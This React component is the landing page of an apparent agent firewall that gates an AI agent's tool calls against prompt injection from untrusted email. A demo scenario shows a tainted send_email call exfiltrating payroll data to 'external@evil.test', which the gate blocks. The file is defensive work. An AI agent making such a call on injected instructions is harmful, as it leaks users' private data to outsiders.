import { useEffect, useState } from 'react';
import {
  ArrowRight,
  Lock,
  Shield,
  ShieldCheck,
  Fingerprint,
  Terminal,
  FileText,
  BarChart3,
  Activity,
  Sparkles,
} from 'lucide-react';
import PassportChip from '../components/PassportChip';
import StatusBadge from '../components/StatusBadge';
import Tilt3DCard from '../components/Tilt3DCard';
import type { Decision, IntentContract } from '../lib/api';

export type AppTab = 'landing' | 'contract' | 'sandbox' | 'benchmarks' | 'stories';

interface LandingViewProps {
  firewallEnabled: boolean;
  contract?: IntentContract;
  onNavigate: (tab: AppTab) => void;
}

interface PipelineScenario {
  id: string;
  label: string;
  tool: string;
  args: string;
  tainted: boolean;
  originEmailId?: string;
  rule: string;
  latencyMs: string;
  decision: Decision;
  explanation: string;
}

const SCENARIOS: PipelineScenario[] = [
  {
    id: 'trusted-read',
    label: 'Trusted Read',
    tool: 'read_email',
    args: '{ folder: "inbox", limit: 5 }',
    tainted: false,
    rule: 'R1 • Read-Only Capability',
    latencyMs: '0.4 ms',
    decision: 'ALLOW',
    explanation: 'Read-only tool invoked under trusted user intent with zero taint.',
  },
  {
    id: 'exfil-deny',
    label: 'Exfiltration Block',
    tool: 'send_email',
    args: '{ to: "external@evil.test", body: "<payroll>" }',
    tainted: true,
    originEmailId: 'email_42',
    rule: 'R3 • Recipient Allow-List Violation',
    latencyMs: '0.7 ms',
    decision: 'DENY',
    explanation: 'Recipient is outside the compiled Intent Contract allow-list.',
  },
  {
    id: 'hitl-escalate',
    label: 'Tainted Escalation',
    tool: 'send_email',
    args: '{ to: "manager@company.com", body: "<summary>" }',
    tainted: true,
    originEmailId: 'email_17',
    rule: 'R4 • Tainted Outbound Gate',
    latencyMs: '0.6 ms',
    decision: 'ESCALATE',
    explanation: 'Allow-listed recipient, but payload carries tainted email provenance — paused for HITL.',
  },
];

const PILLARS = [
  {
    icon: Lock,
    title: 'Pre-Read Intent Contracts',
    description:
      'Compile allowed tools, recipient allow-lists, and outbound limits from the trusted user prompt before any untrusted email enters context.',
  },
  {
    icon: Fingerprint,
    title: 'Taint Passports & Provenance',
    description:
      'Track every argument back to its origin. Untrusted email payloads carry TAINTED passports that cannot silently widen capabilities.',
  },
  {
    icon: ShieldCheck,
    title: 'Deterministic Gate & HITL',
    description:
      'Every tool call is evaluated deterministically into ALLOW, ESCALATE (with raw un-truncated human review), or DENY with idempotency protection.',
  },
] as const;

export default function LandingView({ firewallEnabled, contract, onNavigate }: LandingViewProps) {
  const [activeIdx, setActiveIdx] = useState(1);
  const [paused, setPaused] = useState(false);

  useEffect(() => {
    if (paused) return;
    const timer = window.setInterval(() => {
      setActiveIdx((prev) => (prev + 1) % SCENARIOS.length);
    }, 3600);
    return () => window.clearInterval(timer);
  }, [paused]);

  const current = SCENARIOS[activeIdx];
  const effectiveDecision: Decision = firewallEnabled ? current.decision : 'ALLOW';

  return (
    <div className="space-y-10 animate-fade-slide">
      {/* 3D Spatial Hero Stage */}
      <section className="rounded-3xl bg-gradient-to-br from-slate-950 via-[#091529] to-[#061224] text-white p-8 sm:p-12 border border-cyan-500/20 shadow-[0_25px_90px_-20px_rgba(8,145,178,0.4)] relative overflow-hidden perspective-1200">
        {/* 3D Perspective Receding Floor Grid */}
        <div
          aria-hidden="true"
          style={{ transform: 'rotateX(68deg) translateY(110px) scale(1.6)' }}
          className="pointer-events-none absolute inset-x-0 bottom-0 h-72 bg-arctic-grid opacity-45"
        />
        <div className="pointer-events-none absolute -top-28 -left-24 w-96 h-96 rounded-full bg-arctic-accent/25 blur-3xl" />
        <div className="pointer-events-none absolute -bottom-24 -right-20 w-96 h-96 rounded-full bg-cyan-500/20 blur-3xl" />

        {/* 3D Orbital Firewall Core (Top-Right Ambient Stage) */}
        <div
          aria-hidden="true"
          className="pointer-events-none hidden lg:flex items-center justify-center absolute right-10 top-6 w-44 h-44 preserve-3d opacity-45"
        >
          <div
            className={`absolute inset-0 rounded-full border-2 animate-orbit-a ${
              firewallEnabled ? 'border-cyan-400/60' : 'border-red-400/60'
            }`}
          />
          <div
            className={`absolute inset-4 rounded-full border border-dashed animate-orbit-b ${
              firewallEnabled ? 'border-emerald-400/60' : 'border-amber-400/60'
            }`}
          />
          <div className="animate-float-3d p-3 rounded-2xl bg-slate-900/80 border border-cyan-400/30 shadow-lg">
            <Shield className={`w-7 h-7 ${firewallEnabled ? 'text-cyan-300' : 'text-red-400'}`} />
          </div>
        </div>

        <div className="relative z-10 grid grid-cols-1 lg:grid-cols-12 gap-10 items-center">
          <div className="lg:col-span-7 space-y-6">
            <div className="inline-flex items-center gap-2.5 px-3.5 py-1.5 rounded-full bg-slate-900/80 backdrop-blur border border-cyan-400/30 text-xs font-medium text-cyan-300 shadow-lg">
              <Sparkles className="w-3.5 h-3.5 text-cyan-300" />
              <span>Deterministic Agent Firewall</span>
              <span className="text-slate-600">|</span>
              <span
                className={`inline-flex items-center gap-1.5 ${
                  firewallEnabled ? 'text-emerald-300' : 'text-red-300'
                }`}
              >
                <span
                  className={`w-2 h-2 rounded-full ${
                    firewallEnabled ? 'bg-emerald-400 animate-pulse' : 'bg-red-400'
                  }`}
                />
                {firewallEnabled ? 'Gate Enforced' : 'Gate Bypassed'}
              </span>
            </div>

            <h1 className="text-3xl sm:text-5xl font-bold tracking-tight leading-[1.1]">
              Capability-based execution control for{' '}
              <span className="text-transparent bg-clip-text bg-gradient-to-r from-cyan-300 via-sky-300 to-emerald-300">
                tool-using AI agents.
              </span>
            </h1>

            <p className="text-slate-300 text-base max-w-2xl leading-relaxed">
              LeashGuard isolates untrusted prompt injections from privileged tool execution using
              immutable Intent Contracts, Data Passports, and a deterministic R0–R5 policy gate.
            </p>

            <div className="flex flex-wrap items-center gap-3 pt-1">
              <button
                type="button"
                onClick={() => onNavigate('sandbox')}
                className="inline-flex items-center gap-2 px-5 py-3 rounded-xl text-sm font-semibold bg-gradient-to-r from-arctic-accent to-cyan-500 hover:from-cyan-500 hover:to-arctic-highlight text-white shadow-lg shadow-cyan-900/50 transition-all hover:-translate-y-0.5"
              >
                <Terminal className="w-4 h-4" />
                Launch Judge Sandbox
                <ArrowRight className="w-4 h-4" />
              </button>
              <button
                type="button"
                onClick={() => onNavigate('contract')}
                className="inline-flex items-center gap-2 px-5 py-3 rounded-xl text-sm font-semibold bg-white/5 hover:bg-white/10 backdrop-blur text-slate-100 border border-white/15 transition-all hover:-translate-y-0.5"
              >
                <FileText className="w-4 h-4" />
                Configure Contract
              </button>
            </div>
          </div>

          {/* 3D Tilt Live Policy Simulator */}
          <div
            className="lg:col-span-5"
            onMouseEnter={() => setPaused(true)}
            onMouseLeave={() => setPaused(false)}
          >
            <Tilt3DCard
              intensity={12}
              className="rounded-2xl bg-slate-950/85 backdrop-blur-xl border border-cyan-400/25 p-5 shadow-[0_20px_60px_-15px_rgba(6,182,212,0.35)]"
            >
              <div className="space-y-4">
                <div className="flex items-center justify-between text-xs text-slate-400 font-mono">
                  <span className="inline-flex items-center gap-1.5 text-cyan-300">
                    <Activity className="w-3.5 h-3.5" />
                    LIVE POLICY SIMULATOR
                  </span>
                  <span>{current.latencyMs}</span>
                </div>

                <div className="grid grid-cols-3 gap-1.5 bg-slate-900/90 p-1 rounded-xl border border-slate-800">
                  {SCENARIOS.map((sc, idx) => (
                    <button
                      key={sc.id}
                      type="button"
                      onClick={() => {
                        setPaused(true);
                        setActiveIdx(idx);
                      }}
                      className={`px-2 py-1.5 rounded-lg text-[11px] font-medium transition-all ${
                        idx === activeIdx
                          ? 'bg-arctic-accent text-white shadow-md shadow-cyan-950/60'
                          : 'text-slate-400 hover:text-slate-200'
                      }`}
                    >
                      {sc.label}
                    </button>
                  ))}
                </div>

                <div
                  key={current.id}
                  className="p-4 rounded-xl bg-slate-900/90 border border-slate-800 space-y-3 animate-fade-slide"
                >
                  <div className="flex items-center justify-between gap-2">
                    <code className="text-xs font-mono text-cyan-200">{current.tool}</code>
                    <StatusBadge decision={effectiveDecision} />
                  </div>

                  <pre className="text-[11px] font-mono text-slate-300 bg-slate-950 p-2.5 rounded-lg border border-slate-800 overflow-x-auto">
                    {current.args}
                  </pre>

                  <div className="flex flex-wrap items-center justify-between gap-2">
                    <PassportChip tainted={current.tainted} originEmailId={current.originEmailId} />
                    <span className="text-[11px] font-mono text-slate-400">{current.rule}</span>
                  </div>

                  <p className="text-xs text-slate-300 leading-relaxed border-t border-slate-800 pt-2.5">
                    {firewallEnabled
                      ? current.explanation
                      : 'Firewall bypassed — tool call executes without capability enforcement.'}
                  </p>
                </div>
              </div>
            </Tilt3DCard>
          </div>
        </div>
      </section>

      {contract && (
        <section className="grid grid-cols-2 sm:grid-cols-4 gap-4">
          <Tilt3DCard className="rounded-xl bg-slate-900/80 backdrop-blur border border-white/10 p-4">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
              Active Session
            </p>
            <p className="mt-1 text-sm font-mono font-semibold text-cyan-300 truncate">
              {contract.session_id}
            </p>
          </Tilt3DCard>
          <Tilt3DCard className="rounded-xl bg-slate-900/80 backdrop-blur border border-white/10 p-4">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
              Allowed Tools
            </p>
            <p className="mt-1 text-lg font-semibold text-white">
              {contract.allowed_tools.length} bound
            </p>
          </Tilt3DCard>
          <Tilt3DCard className="rounded-xl bg-slate-900/80 backdrop-blur border border-white/10 p-4">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
              Allow-Listed Recipients
            </p>
            <p className="mt-1 text-lg font-semibold text-white">
              {contract.allowed_recipients.length}
            </p>
          </Tilt3DCard>
          <Tilt3DCard className="rounded-xl bg-slate-900/80 backdrop-blur border border-white/10 p-4">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
              Max Outbound Sends
            </p>
            <p className="mt-1 text-lg font-semibold text-white">
              {contract.max_outbound_sends}
            </p>
          </Tilt3DCard>
        </section>
      )}

      {/* 3D Glassmorphic Architecture Pillars */}
      <section className="grid grid-cols-1 md:grid-cols-3 gap-5">
        {PILLARS.map(({ icon: Icon, title, description }) => (
          <Tilt3DCard
            key={title}
            intensity={10}
            className="h-full rounded-2xl bg-slate-900/75 backdrop-blur-xl border border-white/10 p-6 shadow-lg"
          >
            <div className="space-y-3">
              <div className="w-11 h-11 rounded-xl bg-cyan-500/15 border border-cyan-400/30 flex items-center justify-center text-cyan-300">
                <Icon className="w-5 h-5" />
              </div>
              <h2 className="text-base font-semibold text-white">{title}</h2>
              <p className="text-sm text-slate-300 leading-relaxed">{description}</p>
            </div>
          </Tilt3DCard>
        ))}
      </section>

      <Tilt3DCard
        intensity={6}
        className="rounded-2xl bg-gradient-to-r from-slate-900/90 to-cyan-950/60 border border-cyan-400/25 p-6"
      >
        <div className="flex flex-wrap items-center justify-between gap-4">
          <div>
            <h2 className="text-base font-semibold text-white">Ready to evaluate?</h2>
            <p className="text-sm text-slate-300">
              Inspect Attack Success Rate (ASR) across benign and adversarial suites in the Evaluation Harness.
            </p>
          </div>
          <button
            type="button"
            onClick={() => onNavigate('benchmarks')}
            className="inline-flex items-center gap-2 px-4 py-2.5 rounded-xl text-sm font-semibold bg-cyan-500 hover:bg-cyan-400 text-slate-950 transition-colors"
          >
            <BarChart3 className="w-4 h-4" />
            Open Benchmarks
          </button>
        </div>
      </Tilt3DCard>
    </div>
  );
}
